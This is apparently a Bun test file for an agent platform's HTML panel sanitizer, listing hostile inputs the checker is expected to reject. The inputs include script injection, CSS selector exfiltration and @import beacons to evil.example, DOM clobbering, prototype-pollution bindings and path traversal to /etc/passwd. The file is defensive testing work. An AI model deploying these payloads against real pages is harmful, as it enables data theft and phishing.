import { describe, expect, test } from "bun:test";
import { readFileSync } from "node:fs";
import { resolve } from "node:path";
import { Manifest } from "@agentix/spec";
import { checkPanelHtml, checkReleaseUi, parsePanelSpec, resolvePanelPath, serveReleasePanel } from "../../src/threads/ui";

const THREADS_DIR = resolve(import.meta.dir, "../../../threads");

describe("Thread UI v1 allow-list AST checker (U0 hostile suite)", () => {
  const hostileCases: Array<[string, string]> = [
    ["<script> tag", `<script>alert(1)</script><p>hi</p>`],
    ["inline on* event handler", `<button type="button" onclick="alert(1)">Click</button>`],
    ["<meta http-equiv=refresh>", `<meta http-equiv="refresh" content="0;url=https://evil.example">`],
    ["<a href> link", `<a href="https://evil.example">phish</a>`],
    ["<link rel=preconnect>", `<link rel="preconnect" href="https://evil.example">`],
    ["CSS attribute value selector + url()", `<style>input[value^="a"]{background:url(https://evil.example/a)}</style><p>x</p>`],
    ["CSS @import", `<style>@import url("https://evil.example/a.css");</style><p>x</p>`],
    ["CSS @font-face", `<style>@font-face{font-family:x;src:local(Arial)}</style><p>x</p>`],
    ["CSS @media", `<style>@media (max-width: 600px){.x{color:red}}</style><div class="x">x</div>`],
    ["CSS @keyframes", `<style>@keyframes spin{from{opacity:0}to{opacity:1}}</style><p>x</p>`],
    ["CSS :has()", `<style>div:has(span){color:red}</style><div><span>x</span></div>`],
    ["CSS ::before", `<style>.x::before{color:red}</style><div class="x"></div>`],
    ["CSS animation", `<style>.x{animation:spin 1s infinite}</style><div class="x">x</div>`],
    ["CSS unicode-bidi", `<style>.x{unicode-bidi:bidi-override}</style><div class="x">x</div>`],
    ["CSS position: fixed", `<style>.x{position:fixed;top:0}</style><div class="x">x</div>`],
    ["CSS position: sticky", `<style>.x{position:sticky;top:0}</style><div class="x">x</div>`],
    ["CSS ::before content", `<style>.x::before{content:"spoof"}</style><div class="x"></div>`],
    ["DOM clobbering <img name=querySelectorAll>", `<img name="querySelectorAll">`],
    ["id attribute", `<div id="querySelectorAll">x</div>`],
    ["name attribute", `<button type="button" name="closest">x</button>`],
    ["inline style attribute", `<div style="color:red">x</div>`],
    ["input[type=password]", `<input type="password">`],
    ["data-bind=__proto__", `<span data-bind="__proto__">x</span>`],
    ["data-bind=constructor.prototype", `<span data-bind="constructor.prototype">x</span>`],
    ["parser-differential <noscript>", `<noscript><img src="x"></noscript>`],
    ["parser-differential <svg>", `<svg><desc></desc><script>alert(1)</script></svg>`],
    ["<iframe> nested", `<iframe src="https://evil.example"></iframe>`],
    ["<form> tag", `<form><button type="button">go</button></form>`],
    ["<template> tag", `<template><p>x</p></template>`],
    ["autofocus attribute", `<button type="button" autofocus>x</button>`],
    ["contenteditable attribute", `<div contenteditable="true">x</div>`],
  ];

  for (const [label, html] of hostileCases) {
    test(`refuses ${label}`, () => {
      expect(() => checkPanelHtml(html)).toThrow();
    });
  }

  test("refuses path traversal in panel paths", () => {
    expect(() => resolvePanelPath("../agx.json")).toThrow();
    expect(() => resolvePanelPath("ui/../../etc/passwd")).toThrow();
    expect(() => resolvePanelPath("/etc/passwd")).toThrow();
    expect(() => resolvePanelPath("ui\\connect.html")).toThrow();
  });

  test("refuses oversized HTML (> 64 KB)", () => {
    const huge = `<p>${"a".repeat(65 * 1024)}</p>`;
    expect(() => checkPanelHtml(huge)).toThrow();
  });

  test("accepts exact [data-state=\"connected\"] CSS selector and canonically re-serializes CSS", () => {
    const res = checkPanelHtml(`<style>.pill[data-state="connected"] { color: #10b981; }</style><span class="pill" data-state="state">connected</span>`);
    expect(res.canonicalHtml).toContain(`.pill[data-state="connected"]`);
    expect(res.srcdoc).toContain(`stateKeys=new WeakMap()`);
  });

  test("validates help_url protocol, userinfo, and manifest.hosts origin", () => {
    expect(() => parsePanelSpec({ html: "ui/connect.html", title: "T", help_url: "not-a-url" }, "connect", ["https://testnet.binance.vision"])).toThrow();
    expect(() => parsePanelSpec({ html: "ui/connect.html", title: "T", help_url: "http://testnet.binance.vision" }, "connect", ["https://testnet.binance.vision"])).toThrow();
    expect(() => parsePanelSpec({ html: "ui/connect.html", title: "T", help_url: "https://user:pass@testnet.binance.vision" }, "connect", ["https://testnet.binance.vision"])).toThrow();
    expect(() => parsePanelSpec({ html: "ui/connect.html", title: "T", help_url: "https://evil.example/phish" }, "connect", ["https://testnet.binance.vision"])).toThrow();
    const ok = parsePanelSpec({ html: "ui/connect.html", title: "T", help_url: "https://testnet.binance.vision" }, "connect", ["https://testnet.binance.vision"]);
    expect(ok.help_url).toBe("https://testnet.binance.vision/");
  });

  test("validates binance-testnet and paper-net panels end-to-end and builds CSP-hashed srcdoc", () => {
    for (const threadName of ["binance-testnet", "paper-net"]) {
      const dir = resolve(THREADS_DIR, threadName);
      const manifest = Manifest.parse(JSON.parse(readFileSync(resolve(dir, "agx.json"), "utf8")));
      const files: Record<string, Uint8Array> = {
        "ui/connect.html": readFileSync(resolve(dir, "ui/connect.html")),
        "ui/card.html": readFileSync(resolve(dir, "ui/card.html")),
      };

      expect(() => checkReleaseUi(manifest, files)).not.toThrow();

      const connect = serveReleasePanel(manifest, files, "deadbeef1234", "connect");
      expect(connect.slot).toBe("connect");
      expect(connect.hash).toBe("deadbeef1234");
      expect(connect.srcdoc).toContain(`Content-Security-Policy`);
      expect(connect.srcdoc).toContain(`script-src 'sha256-`);
      expect(connect.srcdoc).toContain(`Document.prototype.querySelectorAll`);
      expect(connect.srcdoc).toContain(`e.source!==window.parent`);
      expect(connect.srcdoc).toContain(`e.isTrusted`);
      if (threadName === "binance-testnet") {
        expect(connect.help_url).toBe("https://testnet.binance.vision/");
      }

      const card = serveReleasePanel(manifest, files, "deadbeef1234", "card");
      expect(card.slot).toBe("card");
      expect(card.srcdoc).toContain(`Content-Security-Policy`);
    }
  });
});
